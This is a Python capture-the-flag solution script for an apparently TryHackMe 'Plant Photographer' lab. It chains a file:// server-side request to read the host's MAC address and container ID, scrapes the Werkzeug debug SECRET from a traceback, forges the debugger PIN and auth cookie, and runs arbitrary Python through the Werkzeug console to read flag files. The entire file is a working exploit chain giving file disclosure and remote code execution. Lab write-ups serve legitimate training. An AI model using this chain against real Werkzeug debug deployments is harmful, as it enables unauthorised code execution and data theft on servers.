#!/usr/bin/env python3
"""Recover the last Plant Photographer flag through the room's Werkzeug console.

Run only against the temporary TryHackMe lab machine for this room.
"""

import argparse
import hashlib
import re
import time
from urllib.parse import urljoin

import requests


def derive_pin(flask_path: str, mac: str, machine_id: str) -> tuple[str, str]:
    mac_decimal = str(int(mac.strip().replace(":", ""), 16))
    digest = hashlib.md5()
    for bit in ("root", "flask.app", "Flask", flask_path, mac_decimal, machine_id):
        digest.update(bit.encode())
    digest.update(b"cookiesalt")
    cookie_name = "__wzd" + digest.hexdigest()[:20]
    digest.update(b"pinsalt")
    digits = ("%09d" % int(digest.hexdigest(), 16))[:9]
    return digits[:3] + "-" + digits[3:6] + "-" + digits[6:], cookie_name


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", help="for example http://MACHINE_IP/")
    parser.add_argument(
        "--flask-path",
        default="/usr/local/lib/python3.10/site-packages/flask/app.py",
        help="confirm the path in the debug traceback",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/") + "/"
    session = requests.Session()

    def file_read(path: str) -> str:
        response = session.get(
            urljoin(base, "download"),
            params={"id": "1", "server": f"file://{path}?"},
            timeout=12,
        )
        response.raise_for_status()
        return response.text

    debug = session.get(urljoin(base, "download"), params={"id": "not-a-number"}, timeout=12)
    secret_match = re.search(r'SECRET\s*=\s*["\']([^"\']+)["\']', debug.text)
    if not secret_match:
        raise SystemExit("Werkzeug SECRET not found; inspect the traceback page manually")
    secret = secret_match.group(1)
    mac = file_read("/sys/class/net/eth0/address").strip()
    cgroup = file_read("/proc/self/cgroup")
    match = re.search(r"(?:/docker/|/docker-)([0-9a-f]{64})", cgroup)
    if not match:
        raise SystemExit("Docker container ID not found in cgroup; inspect Werkzeug get_machine_id()")
    machine_id = match.group(1)
    pin, cookie_name = derive_pin(args.flask_path, mac, machine_id)
    pin_hash = hashlib.md5(pin.encode() + b"shittysalt").hexdigest()[:12]
    cookie = {cookie_name: f"{int(time.time())}|{pin_hash}"}

    expression = "[(p,open(p).read()) for p in __import__('glob').glob('/usr/src/app/flag*.txt')]"
    response = session.get(
        base,
        params={"__debugger__": "yes", "cmd": expression, "frm": "0", "s": secret},
        cookies=cookie,
        timeout=12,
    )
    flags = re.findall(r"THM\{[^}]+\}", response.text)
    if not flags:
        raise SystemExit("No flag in console response; verify PIN algorithm and app path from the lab source")
    for flag in dict.fromkeys(flags):
        print(flag)


if __name__ == "__main__":
    main()
